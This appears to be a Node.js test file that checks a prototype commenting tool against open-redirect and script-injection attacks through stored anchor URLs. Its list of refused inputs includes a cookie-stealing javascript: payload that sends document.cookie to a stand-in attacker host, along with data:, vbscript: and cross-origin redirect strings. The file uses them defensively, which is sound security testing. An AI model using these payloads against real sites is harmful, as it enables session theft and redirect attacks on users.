'use strict';

/**
 * anchor.page is written by the client at add() and stored in Firestore, so
 * anyone who can write a thread controls it, and every *read* of it is
 * untrusted input. openThread hands the URL built from it to
 * location.assign(...), and openHashThread triggers that automatically from
 * `#c=<id>`, so the exploit needs no interaction beyond opening a link.
 *
 * These assertions cover the class, not one payload: the scheme half
 * (javascript:/data:/blob:/vbscript:, including the forms the URL parser
 * normalises), the origin half (protocol-relative, backslash-relative,
 * absolute cross-origin) and credentials on the prototype's own origin — each
 * against every read-path consumer separately, so reverting one call site
 * cannot hide behind another.
 */

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const test = require('node:test');
const vm = require('node:vm');

const TEMPLATE_PATH = path.resolve(__dirname, '..', '..', '..', 'templates', 'proto-comments.js');
const PROTOTYPE_ORIGIN = 'https://proto.example.test';
const CURRENT_PAGE = `${PROTOTYPE_ORIGIN}/proto/index.html`;

const REFUSED_PAGES = [
  ['javascript: with a live payload', 'javascript:fetch("//evil.example/"+document.cookie)'],
  ['javascript: behind a stripped leading tab', '\tJavaScript:alert(1)'],
  ['data: carrying markup', 'data:text/html,<script>alert(1)</script>'],
  ['blob: on the prototype origin', 'blob:https://proto.example.test/2b7d-f00d'],
  ['vbscript:', 'vbscript:msgbox(1)'],
  ['protocol-relative', '//evil.example'],
  ['backslash-relative', '\\\\evil.example'],
  ['absolute cross-origin', 'https://evil.example/steal.html'],
  ['cross-origin wearing the prototype host as a credential', 'https://proto.example.test@evil.example/steal.html'],
  ['same-origin with embedded credentials', 'https://reviewer:secret@proto.example.test/proto/index.html'],
  ['a non-string the store could hold, coerced', ['javascript:alert(1)']],
];

const ACCEPTED_PAGES = [
  ['the page being viewed', 'index.html', `${PROTOTYPE_ORIGIN}/proto/index.html`, 'index.html'],
  ['a sibling relative page', 'm-index.html', `${PROTOTYPE_ORIGIN}/proto/m-index.html`, 'm-index.html'],
  [
    'a relative page in a subdirectory',
    'flows/checkout.html',
    `${PROTOTYPE_ORIGIN}/proto/flows/checkout.html`,
    'checkout.html',
  ],
  [
    'a same-origin absolute URL',
    `${PROTOTYPE_ORIGIN}/proto/m-index.html`,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html`,
    'm-index.html',
  ],
];

function loadTemplate(options = {}) {
  const assigned = [];
  const replaced = [];
  const location = {
    assign: href => assigned.push(href),
    hash: '',
    href: CURRENT_PAGE,
    pathname: '/proto/index.html',
    protocol: 'https:',
    search: '',
    ...(options.location || {}),
  };
  const browser = { __PROTO_COMMENTS_TESTING__: true, console: { info() {} } };
  browser.location = location;
  if (options.protoTools) browser.protoTools = options.protoTools;
  vm.runInNewContext(
    fs.readFileSync(TEMPLATE_PATH, 'utf8'),
    {
      URL,
      URLSearchParams,
      document: {},
      history: {
        replaceState(state, title, href) {
          replaced.push(href);
        },
      },
      location,
      setTimeout,
      window: browser,
    },
    { filename: TEMPLATE_PATH }
  );
  return { api: browser.protoComments.__test, assigned, location, replaced };
}

function makeLayer(harness, config = {}) {
  return new harness.api.CommentLayer({ prototypeId: 'prototype-comments-test', ...config }, { store: {} });
}

// needsRestore hinges on the page alone: no lang, viewport or state to disagree.
function pageOnlyThread(page) {
  return { anchor: { label: 'Buy now', page, state: {}, text: 'Buy now' }, id: 'thread-1' };
}

// A thread that always needs a restore, so openThread reaches location.assign
// whatever the page component says.
function restoringThread(page) {
  return { anchor: { label: 'Buy now', lang: 'en', page, state: {}, text: 'Buy now' }, id: 'thread-1' };
}

test('a stored anchor page outside the prototype origin resolves to no navigable URL', () => {
  const { api } = loadTemplate();
  for (const [label, page] of REFUSED_PAGES) {
    assert.equal(api.navigableUrl(page, CURRENT_PAGE), null, label);
    assert.equal(api.safePageName(page, CURRENT_PAGE), 'index.html', `${label} must read as the page being viewed`);
  }
  for (const [label, page, href, name] of ACCEPTED_PAGES) {
    const url = api.navigableUrl(page, CURRENT_PAGE);
    assert.ok(url, label);
    assert.equal(url.href, href, label);
    assert.equal(api.safePageName(page, CURRENT_PAGE), name, label);
  }
});

test('deepLink refuses a hostile stored anchor and falls back to the page being viewed', () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    const url = makeLayer(harness).deepLink(pageOnlyThread(page));
    assert.equal(url.protocol, 'https:', label);
    assert.equal(url.origin, PROTOTYPE_ORIGIN, label);
    assert.equal(url.username, '', label);
    assert.equal(url.href, `${PROTOTYPE_ORIGIN}/proto/index.html#c=thread-1`, label);
  }
});

test('openThread hands location.assign only a same-origin http(s) URL', async () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    await makeLayer(harness).openThread(restoringThread(page));
    assert.equal(harness.assigned.length, 1, label);
    const assigned = new URL(harness.assigned[0]);
    assert.equal(assigned.protocol, 'https:', label);
    assert.equal(assigned.origin, PROTOTYPE_ORIGIN, label);
    assert.equal(assigned.href, `${PROTOTYPE_ORIGIN}/proto/index.html?lang=en#c=thread-1`, label);
  }
});

test('the automatic #c= deep link cannot navigate to a hostile stored anchor', async () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate({ location: { hash: '#c=thread-1' } });
    const layer = makeLayer(harness);
    layer.threads = [restoringThread(page)];
    layer.openHashThread();
    await Promise.resolve();
    assert.equal(layer.deepLinkHandled, true, label);
    assert.equal(harness.assigned.length, 1, label);
    // Both halves, because an origin check alone still admits `blob:` — its
    // inner URL reports the prototype's own origin.
    assert.equal(new URL(harness.assigned[0]).protocol, 'https:', label);
    assert.equal(new URL(harness.assigned[0]).origin, PROTOTYPE_ORIGIN, label);
  }
});

test('a refused anchor page reads as the current page, so openThread cannot assign in a loop', () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    assert.equal(makeLayer(harness).needsRestore(pageOnlyThread(page)), false, label);
  }
  const harness = loadTemplate();
  const layer = makeLayer(harness);
  assert.equal(layer.needsRestore(pageOnlyThread('index.html')), false, 'the page being viewed needs no restore');
  assert.equal(
    layer.needsRestore(pageOnlyThread(`${PROTOTYPE_ORIGIN}/proto/index.html`)),
    false,
    'same page, spelled absolutely'
  );
  assert.equal(layer.needsRestore(pageOnlyThread('m-index.html')), true, 'a different page still restores');
  // A thread stored without a page used to make needsRestore true forever while
  // deepLink resolved it to the current page — assign, reload, assign again.
  assert.equal(layer.needsRestore(pageOnlyThread(undefined)), false, 'a missing page needs no restore');
  assert.equal(layer.needsRestore(pageOnlyThread('')), false, 'an empty page needs no restore');
  assert.equal(layer.deepLink(pageOnlyThread(undefined)).href, `${PROTOTYPE_ORIGIN}/proto/index.html#c=thread-1`);
});

test('a legitimate anchor still navigates and still deep-links', async () => {
  const harness = loadTemplate();
  const layer = makeLayer(harness);
  await layer.openThread(pageOnlyThread('m-index.html'));
  assert.deepEqual(harness.assigned, [`${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`]);
  assert.deepEqual(harness.replaced, []);

  assert.equal(
    layer.deepLink(pageOnlyThread(`${PROTOTYPE_ORIGIN}/proto/flows/checkout.html`)).href,
    `${PROTOTYPE_ORIGIN}/proto/flows/checkout.html#c=thread-1`
  );
  assert.equal(
    layer.deepLink({
      anchor: { lang: 'ro', page: 'm-index.html', state: { theme: 'dark' }, viewport: 'mobile' },
      id: 't',
    }).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html?theme=dark&lang=ro&viewport=mobile#c=t`
  );
});

test('the carried query string is judged as part of the reference, and survives the fallback', () => {
  const harness = loadTemplate({ protoTools: { carryQS: () => '?viewport=mobile' } });
  const layer = makeLayer(harness);
  assert.equal(
    layer.deepLink(pageOnlyThread('javascript:alert(1)')).href,
    `${PROTOTYPE_ORIGIN}/proto/index.html?viewport=mobile#c=thread-1`
  );
  assert.equal(
    layer.deepLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html?viewport=mobile#c=thread-1`
  );
});

test('a configured prototypeUrl is the base the anchor is judged against', () => {
  const harness = loadTemplate();
  const layer = makeLayer(harness, { prototypeUrl: 'https://canonical.example.test/p/index.html' });
  assert.equal(
    layer.deepLink(pageOnlyThread('m-index.html')).href,
    'https://canonical.example.test/p/m-index.html#c=thread-1'
  );
  assert.equal(
    layer.deepLink(pageOnlyThread(CURRENT_PAGE)).href,
    'https://canonical.example.test/p/index.html#c=thread-1',
    'an anchor on a different origin than the configured prototype is refused too'
  );

  // The schema rejects a non-http prototypeUrl, but the base is derived on the
  // read path too: a config that reached the layer some other way must not
  // become the base a relative anchor is resolved against.
  const bypassed = loadTemplate();
  assert.equal(
    makeLayer(bypassed, { prototypeUrl: 'javascript:alert(1)' }).deepLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`
  );
});
